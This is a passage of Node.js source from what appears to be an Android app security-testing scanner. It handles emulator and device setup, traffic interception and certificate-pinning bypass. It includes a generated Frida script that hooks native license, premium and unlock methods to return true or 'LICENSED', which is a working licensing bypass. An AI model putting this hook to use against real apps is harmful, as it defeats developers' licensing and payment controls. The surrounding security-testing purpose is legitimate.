    ? `Captured ${records.length} request${records.length === 1 ? "" : "s"} from the app across ${hosts.length} host${hosts.length === 1 ? "" : "s"}; ${cleartext.length} cleartext; ${httpsAuth.length} HTTPS request${httpsAuth.length === 1 ? "" : "s"} with authorization headers; ${urlSecrets.length} URL-embedded secret${urlSecrets.length === 1 ? "" : "s"}; ${tlsFailures.length} TLS handshake failure${tlsFailures.length === 1 ? "" : "s"}.${uniqueReplayStatements.length ? ` Impact demonstrated: ${uniqueReplayStatements.join(" ")}` : ""}${systemNoiseCount ? ` Ignored ${systemNoiseCount} system/background request${systemNoiseCount === 1 ? "" : "s"}.` : ""}${caInstalled ? "" : ` The mitmproxy CA was not installed in the system store (${state.playstore ? "Play Store images cannot be rooted" : state.external ? "the external device was not rooted" : "root access unavailable"}); Frida unpinning was used where available.`}`
    : systemNoiseCount
      ? `No application traffic was captured; ignored ${systemNoiseCount} system/background request${systemNoiseCount === 1 ? "" : "s"} (connectivity checks and Play services). The app may not perform network requests, may use certificate pinning, or may bypass the proxy.`
      : "No HTTP or HTTPS traffic was captured while the proxy was active and the app was exercised. The app may not perform network requests, may use certificate pinning, or may bypass the proxy.";
  return {
    id: module.id,
    label: module.label,
    kind: "network",
    status,
    reason,
    ca_installed: caInstalled,
    system_noise_count: systemNoiseCount,
    cleartext_count: cleartext.length,
    auth_https_count: httpsAuth.length,
    url_secret_count: urlSecrets.length,
    tls_failures: tlsFailures.length,
    pinning_bypass: unpinObservations.length > 0,
    pinning_bypass_types: [...new Set(unpinObservations.map((item) => item.type).filter(Boolean))],
    impact: replayImpacts,
    impact_proven: replayImpacts.length > 0,
    bypass_observations: unpinObservations.slice(0, 20),
    observations: await enrichNetworkObservations(records.slice(0, 50).map((record) => ({
      method: record.method,
      url: record.url,
      status: record.status,
      host: safeHost(record.url),
      cleartext: String(record.url || "").startsWith("http://"),
      auth: Object.keys(record.request_headers || {}).some((header) => /authorization|cookie|x-api-key/i.test(header)),
      error: record.error || null,
    }))),
    exchanges: trafficExchanges(records, module.id),
    sensitive,
    commands,
  };
}

function cancelSuite(reviewId) {
  state.suiteCancel = reviewId || null;
  if (state.currentChild) {
    try { state.currentChild.kill("SIGKILL"); } catch { /* ignore */ }
  }
  for (const child of state.extraChildren) {
    try { child.kill("SIGKILL"); } catch { /* ignore */ }
  }
  state.extraChildren.clear();
  if (state.mitm) {
    try { state.mitm.kill("SIGKILL"); } catch { /* ignore */ }
    state.mitm = null;
  }
}

function normalizeDeviceMode(value) {
  const mode = String(value || "").trim();
  return ["emulator", "playstore", "external"].includes(mode) ? mode : DEFAULT_DEVICE_MODE;
}

function moduleNeedsAppUi(module) {
  return ["login", "monkey", "frida", "network", "objection"].includes(String(module?.kind || "")) || module?.id === "injection";
}

function externalConfigured() {
  return Boolean(externalRuntime.serial || externalRuntime.address || externalRuntime.server);
}

function parseGetprop(stdout) {
  const props = {};
  for (const line of String(stdout || "").split(/\r?\n/)) {
    const match = line.match(/^\[([^\]]+)\]: \[(.*)\]$/);
    if (match) props[match[1]] = match[2];
  }
  return props;
}

function externalAdbEnv() {
  return externalRuntime.server ? { ADB_SERVER_SOCKET: `tcp:${externalRuntime.server}` } : {};
}

async function externalDeviceDetails(serial) {
  const result = await run(["adb", "-s", serial, "shell", "getprop"], {
    timeoutMs: 15000,
    maxOutput: 256 * 1024,
    env: externalAdbEnv(),
  });
  if (result.code !== 0) {
    return { error: String(result.stderr || "Could not read device properties.").trim().slice(0, 300) };
  }
  const props = parseGetprop(result.stdout);
  return {
    manufacturer: props["ro.product.manufacturer"] || null,
    model: props["ro.product.model"] || null,
    release: props["ro.build.version.release"] || null,
    api_level: Number(props["ro.build.version.sdk"]) || null,
    abi: props["ro.product.cpu.abi"] || null,
    build: props["ro.build.display.id"] || null,
  };
}

let externalDevicesCache = { at: 0, promise: null, value: null };

async function listExternalDevicesUncached() {
  if (!externalConfigured()) {
    return { external_configured: false, adb_server: null, selected_serial: null, devices: [] };
  }
  const listing = await run(["adb", "devices", "-l"], { timeoutMs: 8000, env: externalAdbEnv() }).catch((error) => ({
    code: -1,
    stderr: String(error?.message || error),
    stdout: "",
  }));
  if (listing.code !== 0) {
    // The external ADB server is optional infrastructure. An unreachable
    // server must not turn the admin view into a stream of HTTP 502s.
    return {
      external_configured: true,
      adb_server: externalRuntime.server || null,
      selected_serial: externalRuntime.serial || null,
      adb_online: false,
      error: `External ADB server ${externalRuntime.server || "(not set)"} is unreachable: ${String(listing.stderr || "adb devices failed.").trim().slice(0, 300)}`,
      devices: [],
    };
  }
  const selectedSerial = externalRuntime.serial || state.serial || null;
  const devices = [];
  for (const parsed of parseAdbDevices(listing.stdout)) {
    const details = parsed.accessible
      ? await externalDeviceDetails(parsed.serial).catch((error) => ({ error: String(error?.message || error) }))
      : {};
    const selected = Boolean(selectedSerial && parsed.serial === selectedSerial);
    devices.push({
      ...parsed,
      ...details,
      selected,
      leased_review_id: selected ? (state.deviceReviewId || null) : null,
      note: externalDeviceNote(parsed),
    });
  }
  if (selectedSerial && !devices.some((item) => item.serial === selectedSerial)) {
    devices.push({
      serial: selectedSerial,
      state: "not_connected",
      accessible: false,
      unauthorized: false,
      offline: false,
      selected: true,
      note: "The configured external device is not visible on the ADB server.",
    });
  }
  return {
    external_configured: true,
    adb_server: externalRuntime.server || null,
    selected_serial: selectedSerial,
    adb_online: true,
    devices,
  };
}

async function listExternalDevices() {
  const now = Date.now();
  if (externalDevicesCache.value && now - externalDevicesCache.at < 15000) {
    return externalDevicesCache.value;
  }
  if (externalDevicesCache.promise) return externalDevicesCache.promise;
  externalDevicesCache.promise = listExternalDevicesUncached()
    .then((value) => {
      externalDevicesCache = { at: Date.now(), promise: null, value };
      return value;
    })
    .finally(() => { externalDevicesCache.promise = null; });
  return externalDevicesCache.promise;
}

function playstoreAvailable() {
  try {
    return fs.existsSync(path.join(os.homedir(), ".android", "avd", `${PLAYSTORE_AVD}.ini`));
  } catch {
    return false;
  }
}

function configureAdbTransport(mode) {
  if (mode === "external" && externalRuntime.server) {
    process.env.ADB_SERVER_SOCKET = `tcp:${externalRuntime.server}`;
  } else {
    delete process.env.ADB_SERVER_SOCKET;
  }
}

function startEmulatorAdbProxy() {
  if (state.adbProxy) return;
  try {
    const proxy = spawn("socat", [
      `TCP-LISTEN:${PLAYSTORE_ADB_PROXY_PORT},fork,reuseaddr`,
      "TCP:127.0.0.1:5555",
    ], { stdio: ["ignore", "pipe", "pipe"] });
    state.adbProxy = proxy;
    proxy.stdout.on("data", (chunk) => log("[adb-proxy]", String(chunk).trim().slice(0, 200)));
    proxy.stderr.on("data", (chunk) => log("[adb-proxy:err]", String(chunk).trim().slice(0, 200)));
    proxy.on("exit", () => { if (state.adbProxy === proxy) state.adbProxy = null; });
    log("emulator adb proxy listening", PLAYSTORE_ADB_PROXY_PORT, "-> 127.0.0.1:5555");
  } catch (error) {
    log("could not start emulator adb proxy", String(error?.message || error));
  }
}

function stopEmulatorAdbProxy() {
  if (!state.adbProxy) return;
  try { state.adbProxy.kill("SIGTERM"); } catch { /* ignore */ }
  state.adbProxy = null;
}

async function ensureExternalDevice() {
  if (!externalConfigured()) {
    throw new Error("External device mode is selected, but no host ADB address or serial is configured. Set them in Infrastructure > Runners > External devices.");
  }
  configureAdbTransport("external");
  state.mode = "external";
  state.external = true;
  state.playstore = false;
  state.avd = null;
  if (externalRuntime.address) {
    const connect = await run(["adb", "connect", externalRuntime.address], { timeoutMs: 30000 });
    log("adb connect", externalRuntime.address, String(connect.stdout || connect.stderr || "").trim());
    state.serial = externalRuntime.address;
  }
  if (externalRuntime.serial) state.serial = externalRuntime.serial;
  if (!state.serial) {
    const devices = await run(["adb", "devices"], { timeoutMs: 15000 });
    const candidates = String(devices.stdout || "")
      .split(/\r?\n/)
      .map((line) => line.trim().split(/\s+/))
      .filter((parts) => parts.length >= 2 && parts[1] === "device")
      .map((parts) => parts[0]);
    if (!candidates.length) {
      throw new Error("No external Android device is authorized. Connect the device, enable USB or wireless debugging, and select its serial in Infrastructure > Runners > External devices.");
    }
    if (candidates.length > 1) {
      throw new Error(`Multiple external Android devices are connected (${candidates.join(", ")}). Select one in Infrastructure > Runners > External devices.`);
    }
    state.serial = candidates[0];
  }
  const wait = await adb(["wait-for-device"], { timeoutMs: 30000 });
  if (wait.code !== 0) throw new Error(`External device ${state.serial} is not available: ${String(wait.stderr || wait.stdout || "").trim()}`);
  const boot = await adb(["shell", "getprop", "sys.boot_completed"], { timeoutMs: 15000 });
  if (String(boot.stdout || "").trim() !== "1") {
    throw new Error(`External device ${state.serial} is connected but Android has not finished booting.`);
  }
  const sdk = await adb(["shell", "getprop", "ro.build.version.sdk"], { timeoutMs: 15000 }).catch(() => null);
  state.apiLevel = Number(String(sdk?.stdout || "").trim()) || null;
  if (!(await ensureSystemProviders())) {
    throw new Error(`External device ${state.serial} booted but its system providers are not ready.`);
  }
  state.ready = true;
  const rooted = await externalAdbRooted();
  state.rooted = rooted;
  state.detail = `External device ${state.serial} is ready${rooted ? " (rooted)" : ""}.`;
  state.fridaReady = false;
  state.fridaReason = rooted || EXTERNAL_ALLOW_ROOT
    ? null
    : "External device mode does not modify or root the device, so Frida and Objection are unavailable. Root it with adb root first, or set ANDROID_EXTERNAL_ALLOW_ROOT=true only for a disposable, rooted test device.";
  log("external device ready", state.serial, rooted ? "rooted" : "");
}

async function detectPairipGate() {
  const foreground = await adb(["shell", "dumpsys", "window"], { timeoutMs: 20000 }).catch(() => null);
  const windowText = String(foreground?.stdout || "");
  if (/pairip\.licensecheck/i.test(windowText)) return { type: "pairip", detail: "PairIP LicenseActivity is foreground" };
  const xml = await dumpUi().catch(() => null);
  const text = String(xml || "");
  if (/pairip\.licensecheck/i.test(text)) return { type: "pairip", detail: "PairIP LicenseActivity is visible" };
  if (/Something went wrong/i.test(text) && /Google Play/i.test(text)) {
    return { type: "pairip", detail: "Google Play license dialog is visible" };
  }
  return null;
}

function gateSkipReason(gate) {
  if (!gate) return PAIRIP_REASON;
  if (gate.type === "native_gate" && gate.reason) return gate.reason;
  return gate.reason || PAIRIP_REASON;
}

// A native startup gate is an application defense: the launcher calls a JNI
// license check, gets false, and throws before the UI exists. Detect it from a
// clean launch so app-UI modules are skipped with an actionable reason instead
// of each one dying in the same crash. This is deliberately detection only;
// the scanner must not auto-patch or hook the gate.
async function detectNativeStartupGate(packageName, launcherActivity, { launch = true } = {}) {
  if (!packageName) return null;
  if (launch) {
    await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
    // Start from a clean buffer so an earlier crash cannot be attributed to
    // this package.
    await adb(["logcat", "-b", "crash", "-c"], { timeoutMs: 15000 }).catch(() => null);
    await adb(["logcat", "-c"], { timeoutMs: 15000 }).catch(() => null);
    await sleep(500);
    await launchApp(packageName, launcherActivity).catch(() => null);
    await sleep(4500);
  }
  const text = `${await readCrashBuffer()}\n${await readRecentLogcatAll()}`;
  // Packaging and linker failures are a different class; auto-extract owns them.
  if (/UnsatisfiedLinkError|EM_AARCH64|SoLoaderDSONotFoundError|couldn't find DSO/i.test(text)) return null;
  if (!/java\.lang\.SecurityException/i.test(text)) return null;
  const messageLine = text.split(/\r?\n/).find((line) => /Native gate locked|patch\s+lib\/[^\s;]+\.so/i.test(line));
  if (!messageLine) return null;
  const library = messageLine.match(/(lib\/[^\s;]+\.so)/i)?.[1] || null;
  const thrownFrom = text.match(/\bat\s+([A-Za-z0-9_.$]+)\.onCreate\b/)?.[1] || null;
  // Strip the logcat prefix and the exception wrapper so the reason reads as
  // the app's own message rather than a raw log line.
  const securityText = (text.match(/SecurityException:\s*([^\r\n]+)/i)?.[1] || messageLine).trim();
  const gateMessage = securityText
    .replace(/^java\.lang\.SecurityException:\s*/i, "")
    .replace(/\s+/g, " ")
    .slice(0, 200);
  const detail = [
    library ? `${library} refused to license the process` : "the native license check refused to license the process",
    thrownFrom ? `in ${thrownFrom}.onCreate` : null,
    gateMessage ? `(${gateMessage})` : null,
  ].filter(Boolean).join(" ");
  return {
    type: "native_gate",
    library,
    detail,
    reason: `Native startup gate blocked the app UI: ${detail} Patch the native library or hook its JNI license check (for example the class method that returns the license boolean) before running app-UI modules. This is an application defense, not a finding.`,
  };
}

async function detectPlayIntegrityGate(packageName) {
  const text = [
    await readCrashBuffer().catch(() => ""),
    await readRecentLogcatAll().catch(() => ""),
    await readRecentLogcat(packageName).catch(() => ""),
    String(await dumpUi().catch(() => "")),
  ].join("\n");
  return playIntegrityGateFromText(text);
}

function gateBlocksModule(gate, module) {
  if (!gate) return false;
  if (gate.type === "play_integrity") {
    return module.id === "login" || module.auth_context === "authenticated";
  }
  return moduleNeedsAppUi(module);
}

function nativeGateScriptPath(reviewId) {
  const safe = String(reviewId || "review").replace(/[^A-Za-z0-9-]/g, "").slice(0, 32) || "review";
  return path.join(os.tmpdir(), `helio-nativegate-${safe}-${crypto.randomBytes(3).toString("hex")}.js`);
}

// Build a bounded Frida payload that hooks the JNI gate methods named by the
// static analyzer. The hook also installs itself from Activity/Application
// onCreate, because app classes are often not loaded when the script first
// runs under a spawn.
function buildNativeGateHookScript(hints = [], gate = null) {
  const candidates = (Array.isArray(hints) ? hints : [])
    .map((item) => ({
      className: String(item?.className || item?.class || "").trim(),
      method: String(item?.method || item?.name || "").trim(),
      returns: String(item?.returns || item?.return_type || "boolean").trim(),
    }))
    .filter((item) => /^[A-Za-z_$][\w.$]*$/.test(item.className)
      && /^[A-Za-z_$][\w$]*$/.test(item.method))
    .slice(0, 30);
  const library = String(gate?.library || "").replace(/^lib\//i, "").replace(/\.so$/i, "");
  return `function __helioNativeGateHook() {
  function emit(type, data) {
    try { send(Object.assign({ type: type, bypassed: true }, data || {})); } catch (error) {}
  }
  var HINTS = ${JSON.stringify(candidates)};
  var LIBRARY = ${JSON.stringify(library)};
  var hooked = {};
  function valueFor(returns) {
    if (/boolean/i.test(returns)) return true;
    if (/^(?:int|long|short|byte|java\\.lang\\.(?:Integer|Long))$/i.test(returns)) return 1;
    if (/String/i.test(returns)) return "LICENSED";
    return null;
  }
  function hookClass(className, methodName, returns) {
    var key = className + "#" + methodName;
    if (hooked[key]) return 0;
    var value = valueFor(returns);
    if (value === null) return 0;
    var cls = null;
    try { cls = Java.use(className); } catch (error) { return 0; }
    var declared = [];
    try { declared = cls.class.getDeclaredMethods(); } catch (error) { return 0; }
    var installed = 0;
    for (var index = 0; index < declared.length; index += 1) {
      var method = declared[index];
      if (String(method.getName()) !== methodName) continue;
      try {
        if ((Number(method.getModifiers()) & 0x100) === 0) continue;
        var wrapper = cls[methodName];
        if (!wrapper) continue;
        wrapper.implementation = function () {
          emit("bypass.nativeGate", {
            className: className,
            method: methodName,
            value: value,
            library: LIBRARY || null,
          });
          return value;
        };
        installed += 1;
      } catch (error) {}
    }
    if (installed) {
      hooked[key] = true;
      emit("bypass.nativeGateInstalled", {
        className: className,
        method: methodName,
        count: installed,
        library: LIBRARY || null,
      });
    }
    return installed;
  }
  function hookHints() {
    var installed = 0;
    for (var index = 0; index < HINTS.length; index += 1) {
      installed += hookClass(HINTS[index].className, HINTS[index].method, HINTS[index].returns);
    }
    return installed;
  }
  function hookLoaded() {
    var installed = 0;
    try {
      var classes = Java.enumerateLoadedClassesSync();
      for (var index = 0; index < classes.length; index += 1) {
        var name = classes[index];
        if (!/(gate|licen[cs]e|pairip|premium|unlock)/i.test(name)) continue;
        var cls = null;
        try { cls = Java.use(name); } catch (error) { continue; }
        var declared = [];
        try { declared = cls.class.getDeclaredMethods(); } catch (error) { continue; }
        for (var methodIndex = 0; methodIndex < declared.length; methodIndex += 1) {
          var method = declared[methodIndex];
          try {
            if ((Number(method.getModifiers()) & 0x100) === 0) continue;
            var methodName = String(method.getName());
            if (!/(licen[cs]e|gate|premium|unlock|pro|valid)/i.test(methodName)) continue;
            var returns = String(method.getReturnType().getName());
            installed += hookClass(name, methodName, returns);
          } catch (error) {}
        }
      }
    } catch (error) {}
    return installed;
  }
  hookHints();
  try {
    var Activity = Java.use("android.app.Activity");
    Activity.onCreate.overload("android.os.Bundle").implementation = function (bundle) {
      hookHints();
      hookLoaded();
      this.onCreate(bundle);
    };
  } catch (error) {}
  try {
    var Application = Java.use("android.app.Application");
    Application.onCreate.implementation = function () {
      hookHints();
      hookLoaded();
      this.onCreate();
    };
  } catch (error) {}
  emit("bypass.nativeGateReady", { count: HINTS.length, library: LIBRARY || null });
}
// performNow runs before the spawned process resumes. Java.perform is queued and
// can lose the race against a fast Activity.onCreate on a host emulator.
if (typeof Java.performNow === "function") Java.performNow(__helioNativeGateHook);
else Java.perform(__helioNativeGateHook);`;
}

function installNativeGateBypass(reviewId, gate, hints) {
  const script = buildNativeGateHookScript(hints, gate);
  const scriptPath = nativeGateScriptPath(reviewId);
  try {
    fs.writeFileSync(scriptPath, script, "utf8");
  } catch (error) {
    log("native startup gate bypass could not be written", String(error));
    return null;
  }
  if (!(state.fridaStartupScripts instanceof Set)) state.fridaStartupScripts = new Set();
  state.fridaStartupScripts.add(scriptPath);
  return scriptPath;
}

async function enableEmulatorNetwork() {
  // Some API 34 images boot with airplane mode on and Wi-Fi disconnected. The
  // collaborator listener is only reachable through 10.0.2.2, so bring the
  // emulator network up before any SSRF or callback probe runs.
  await adb(["shell", "settings", "put", "global", "airplane_mode_on", "0"], { timeoutMs: 15000 }).catch(() => null);
  await adb(["shell", "am", "broadcast", "-a", "android.intent.action.AIRPLANE_MODE", "--ez", "state", "false"], { timeoutMs: 15000 }).catch(() => null);
  await adb(["shell", "svc", "wifi", "enable"], { timeoutMs: 15000 }).catch(() => null);
  for (let attempt = 0; attempt < 12; attempt += 1) {
    // The emulator's default interface name depends on the system image:
    // wlan0 on some API levels, eth0/radio0 on others. Checking only wlan0
    // reported "network unavailable" on a working device and silently
    // skipped callback/SSRF probes.
    const addr = await adb(["shell", "ip", "addr"], { timeoutMs: 10000 }).catch(() => null);
    const route = await adb(["shell", "ip", "route"], { timeoutMs: 10000 }).catch(() => null);
    const text = `${addr?.stdout || ""}\n${route?.stdout || ""}`;
    if (/inet\s+10\.0\.2\.\d+\//.test(text) || /10\.0\.2\.\d+/.test(route?.stdout || "")) {
      log("emulator network ready");
      return true;
    }
    await sleep(1000);
  }
  log("emulator network unavailable; callback probes may be skipped");
  return false;
}

function waitForPort(port, timeoutMs = 1000) {
  return new Promise((resolve) => {
    const socket = net.connect({ host: "127.0.0.1", port });
    let settled = false;
    const finish = (value) => {
      if (settled) return;
      settled = true;
      try { socket.destroy(); } catch { /* ignore */ }
      resolve(value);
    };
    socket.setTimeout(timeoutMs);
    socket.once("connect", () => finish(true));
    socket.once("timeout", () => finish(false));
    socket.once("error", () => finish(false));
  });
}

async function waitForEmulatorPorts(timeoutMs = EMULATOR_PORT_TIMEOUT_MS) {
  const started = Date.now();
  while (Date.now() - started < timeoutMs) {
    const [consoleOpen, adbOpen] = await Promise.all([waitForPort(5554), waitForPort(5555)]);
    if (consoleOpen && adbOpen) return true;
    await sleep(1000);
  }
  return false;
}

function emulatorSnapshotExists(avdName, snapshotName = SNAPSHOT_NAME) {
  if (!SNAPSHOT_ENABLED || !snapshotName) return false;
  const snapshotDir = path.join(os.homedir(), ".android", "avd", `${avdName}.avd`, "snapshots", snapshotName);
  try {
    return fs.existsSync(snapshotDir) && fs.readdirSync(snapshotDir).length > 0;
  } catch {
    return false;
  }
}

// A QEMU snapshot is only restorable with the RAM size it was saved with.
// The golden image can carry a snapshot saved by a differently configured
// launcher (for example 2048 MB instead of 1536 MB); restoring it hangs until
// the boot timeout. Read the snapshot's hardware profile so the launch uses
// the same values, and skip snapshots whose GPU mode would conflict.
function emulatorSnapshotHardware(avdName, snapshotName = SNAPSHOT_NAME) {
  try {
    const file = path.join(os.homedir(), ".android", "avd", `${avdName}.avd`, "snapshots", snapshotName, "hardware.ini");
    const text = fs.readFileSync(file, "utf8");
    const values = {};
    for (const line of text.split(/\r?\n/)) {
      const match = line.match(/^\s*([A-Za-z0-9_.]+)\s*=\s*(.*?)\s*$/);
      if (match) values[match[1]] = match[2];
    }
    return {
      ramMb: Number.parseInt(values["hw.ramSize"], 10) || null,
      cores: Number.parseInt(values["hw.cpu.ncore"], 10) || null,
      gpuEnabled: /^true$/i.test(values["hw.gpu.enabled"] || ""),
      gpuMode: values["hw.gpu.mode"] || null,
    };
  } catch {
    return null;
  }
}

function removeEmulatorSnapshot(avdName, snapshotName = SNAPSHOT_NAME) {
  const snapshotDir = path.join(os.homedir(), ".android", "avd", `${avdName}.avd`, "snapshots", snapshotName);
  try {
    fs.rmSync(snapshotDir, { recursive: true, force: true });
    log("snapshot removed", avdName, snapshotName);
  } catch (error) {
    log("snapshot removal failed", String(error?.message || error));
  }
}

async function systemImageInstalled(image) {
  // The baked/golden SDK images are already on disk. Checking the filesystem
  // first avoids spawning `sdkmanager --list_installed` for every module (and
  // avoids the license/install storm when that command is slow under load).
  const root = String(process.env.ANDROID_SDK_ROOT || process.env.ANDROID_HOME || "/opt/android-sdk").trim();
  const parts = String(image || "").split(";").filter(Boolean);
  if (parts[0] === "system-images" && parts.length >= 4) {
    const directory = path.join(root, ...parts);
    if (fs.existsSync(path.join(directory, "system.img"))) return true;
  }
  const result = await run(["sdkmanager", "--list_installed"], { timeoutMs: 120000, maxOutput: 200000 });
  return String(result.stdout || "").includes(image);
}

function writeAvdConfig(name) {
  const configFile = path.join(os.homedir(), ".android", "avd", `${name}.avd`, "config.ini");
  try {
    let text = fs.existsSync(configFile) ? fs.readFileSync(configFile, "utf8") : "";
    const set = (key, value) => {
      const pattern = new RegExp(`^${key}\\s*=.*$`, "m");
      text = pattern.test(text)
        ? text.replace(pattern, `${key}=${value}`)
        : `${text.trimEnd()}\n${key}=${value}\n`;
    };
    set("hw.lcd.width", "720");
    set("hw.lcd.height", "1280");
    set("hw.lcd.density", "320");
    set("hw.ramSize", "2048M");
    fs.writeFileSync(configFile, text, "utf8");
  } catch {
    // The emulator can still boot with the AVD defaults.
  }
}

// Baked images cover the common matrix. If a selected API level is missing,
// install the matching SDK image and create the AVD on the spot. The AVD
// config lives in the review volume; the SDK image is reinstalled if the
// container is recreated.
async function ensureAvdImage({ apiLevel, image, avdName }) {
  if (!(await systemImageInstalled(image))) {
    state.detail = `Installing Android system image for API ${apiLevel} (${image})...`;
    log("installing system image", image);
    await run(["sh", "-c", "yes | sdkmanager --licenses >/dev/null 2>&1 || true"], { timeoutMs: 120000 });
    const install = await run(["sh", "-c", `yes | sdkmanager --install "${image}"`], {
      timeoutMs: Number(process.env.ANDROID_IMAGE_INSTALL_TIMEOUT_MS || 1800000),
      maxOutput: 40000,
    });
    if (install.code !== 0) {
      throw new Error(`No installable Android system image for API ${apiLevel} (${image}). ${String(install.stderr || install.stdout || "").slice(0, 400)}`);
    }
  }
  const ini = path.join(os.homedir(), ".android", "avd", `${avdName}.ini`);
  if (!fs.existsSync(ini)) {
    state.detail = `Creating Android AVD ${avdName}...`;
    const create = await run(["sh", "-c", `echo no | avdmanager create avd -n "${avdName}" -k "${image}" --force`], {
      timeoutMs: 180000,
      maxOutput: 20000,
    });
    if (create.code !== 0) {
      throw new Error(`Could not create Android AVD ${avdName}: ${String(create.stderr || create.stdout || "").slice(0, 400)}`);
    }
  }
  writeAvdConfig(avdName);
}

async function stopStaleNetsimd() {
  const alive = async () => {
    const result = await run(["pgrep", "-x", "netsimd"], { timeoutMs: 5000 }).catch(() => null);
    return Boolean(String(result?.stdout || "").trim());
  };
  if (!(await alive())) return;
  // netsimd can ignore SIGTERM while an emulator is disconnecting. A stale
  // legacy netsimd left behind across an emulator upgrade serves the new
  // emulator's WiFi facade without its slirp DHCP path, leaving wlan0 DOWN.
  await run(["pkill", "-TERM", "-x", "netsimd"], { timeoutMs: 10000 }).catch(() => null);
  for (let attempt = 0; attempt < 5; attempt += 1) {
    if (!(await alive())) return;
    await sleep(200);
  }
  await run(["pkill", "-KILL", "-x", "netsimd"], { timeoutMs: 10000 }).catch(() => null);
  for (let attempt = 0; attempt < 5; attempt += 1) {
    if (!(await alive())) return;
    await sleep(100);
  }
  log("could not stop stale netsimd process");
}

async function ensureEmulatorUnlocked({ prefer32 = false, mode = state.mode || DEFAULT_DEVICE_MODE, restoreSnapshot = false } = {}) {
  const requestedMode = normalizeDeviceMode(mode);
  if (requestedMode === "external") {
    if (state.ready && state.mode === "external" && state.serial && state.external) return;
    if (state.booting) await state.booting.catch(() => null);
    if (state.ready) await stopEmulator("device mode switch");
    state.booting = ensureExternalDevice().catch((error) => {
      state.detail = String(error?.message || error);
      state.booting = null;
      throw error;
    }).finally(() => { state.booting = null; });
    return state.booting;
  }

  if (state.manualStop) {
    throw Object.assign(new Error("The device was stopped manually. Press Start to boot it."), { status: 409 });
  }
  const desiredAvd = requestedMode === "playstore" ? PLAYSTORE_AVD : prefer32 ? AVD_NAME_32 : AVD_NAME;
  const desiredImage = requestedMode === "playstore" ? PLAYSTORE_IMAGE : prefer32 ? SYSTEM_IMAGE_32 : SYSTEM_IMAGE;
  const desiredApi = requestedMode === "playstore" ? PLAYSTORE_API_LEVEL : prefer32 ? API_LEVEL_32 : API_LEVEL;
  if (state.ready && state.avd === desiredAvd && state.mode === requestedMode) return;
  if (state.booting) {
    await state.booting.catch(() => null);
  }
  if (state.ready && (state.avd !== desiredAvd || state.mode !== requestedMode)) {
    await stopEmulator("device mode switch");
  }
  if (state.ready) return;
  const bootController = new AbortController();
  const bootSignal = bootController.signal;
  state.bootAbort = bootController;
  const checkBootAborted = () => {
    if (bootSignal.aborted) {
      throw Object.assign(new Error("Emulator boot cancelled by stop."), { code: "BOOT_ABORTED" });
    }
  };
  const bootPromise = (async () => {
    configureAdbTransport(requestedMode);
    state.detail = requestedMode === "playstore"
      ? "Preparing the Play Store emulator."
      : "Preparing the Android emulator.";
    await ensureAvdImage({ apiLevel: desiredApi, image: desiredImage, avdName: desiredAvd });
    checkBootAborted();
    state.detail = requestedMode === "playstore"
      ? "Starting the Play Store emulator."
      : "Starting the Android emulator.";
    log("starting emulator", desiredAvd, desiredImage, `(${requestedMode})`);
    // A previous node process can leave an orphan qemu process and stale adb
    // transports behind. wait-for-device then fails with
    // "more than one device/emulator" and no module can start.
    await run(["pkill", "-f", "qemu-system-x86"], { timeoutMs: 10000 }).catch(() => null);
    await stopStaleNetsimd();
    await run(["adb", "kill-server"], { timeoutMs: 10000 }).catch(() => null);
    await run(["adb", "start-server"], { timeoutMs: 15000 }).catch(() => null);
    state.serial = null;
    // A killed emulator can leave AVD locks behind. They make the next boot
    // fail with "Running multiple emulators with the same AVD".
    try {
      const avdDir = path.join(os.homedir(), ".android", "avd", `${desiredAvd}.avd`);
      if (fs.existsSync(avdDir)) {
        for (const entry of fs.readdirSync(avdDir)) {
          if (entry.endsWith(".lock")) {
            fs.rmSync(path.join(avdDir, entry), { force: true });
          }
        }
      }
      fs.rmSync(path.join(os.homedir(), ".android", "avd", "running"), { recursive: true, force: true });
    } catch {
      // Best effort only; the emulator will report the real error if a lock is live.
    }
    // A review volume can survive many boots. After a killed emulator the
    // local quickboot snapshot may be unusable and a restore then hangs. The
    // golden volume is immutable, so refresh the snapshot before every launch
    // and always restore from a pristine copy.
    const goldenSnap = path.join("/opt/android-golden", "avd", `${desiredAvd}.avd`, "snapshots", SNAPSHOT_NAME);
    const localSnap = path.join(os.homedir(), ".android", "avd", `${desiredAvd}.avd`, "snapshots", SNAPSHOT_NAME);
    let snapshotCopied = false;
    if (!PREWARM_MODE && fs.existsSync(path.join(goldenSnap, "ram.bin"))) {
      try {
        const markerFile = path.join(localSnap, ".helioscan-golden.json");
        const goldenStat = fs.statSync(path.join(goldenSnap, "ram.bin"));
        const goldenMarker = { size: goldenStat.size, mtimeMs: Math.round(goldenStat.mtimeMs) };
        let currentMarker = null;
        try { currentMarker = JSON.parse(fs.readFileSync(markerFile, "utf8")); } catch { currentMarker = null; }
        const localRam = path.join(localSnap, "ram.bin");
        const localValid = fs.existsSync(localRam)
          && currentMarker
          && Number(currentMarker.size) === goldenMarker.size
          && Number(currentMarker.mtimeMs) === goldenMarker.mtimeMs;
        if (!localValid) {
          fs.rmSync(localSnap, { recursive: true, force: true });
          fs.mkdirSync(path.dirname(localSnap), { recursive: true });
          fs.cpSync(goldenSnap, localSnap, { recursive: true });
          fs.writeFileSync(markerFile, `${JSON.stringify(goldenMarker)}\n`, "utf8");
          snapshotCopied = true;
          log("refreshed quickboot snapshot from golden", desiredAvd);
        }
      } catch (error) {
        log("snapshot refresh failed", String(error?.message || error).slice(0, 300));
      }
    }
    const modernEmulator = state.emulatorFlavor === "modern-swangle"
      && requestedMode === "emulator"
      && fs.existsSync(MODERN_EMULATOR_BIN);
    const launchGpuMode = modernEmulator
      ? MODERN_EMULATOR_GPU
      : String(process.env.ANDROID_GPU_MODE || "off");
    // SNAPSHOT_EXCLUDE_API_LEVELS is already parsed into numbers.
    let useSnapshot = !modernEmulator
      && (restoreSnapshot || !PREWARM_MODE)
      && !SNAPSHOT_EXCLUDE_API_LEVELS.includes(desiredApi)
      && emulatorSnapshotExists(desiredAvd);
    const snapshotHardware = useSnapshot ? emulatorSnapshotHardware(desiredAvd) : null;
    if (useSnapshot && snapshotHardware?.gpuMode && snapshotHardware.gpuEnabled
      && snapshotHardware.gpuMode !== launchGpuMode && snapshotHardware.gpuMode !== "guest") {
      // Restoring a snapshot saved with a different renderer can abort the
      // emulator inside gfxstream/Vulkan (for example swiftshader_indirect ->
      // off). Cold boot with the current renderer instead of trusting quickboot.
      log("snapshot gpu mode differs; disabling quickboot", desiredAvd, snapshotHardware.gpuMode, "->", launchGpuMode);
      useSnapshot = false;
      if (!PREWARM_MODE) removeEmulatorSnapshot(desiredAvd);
    }
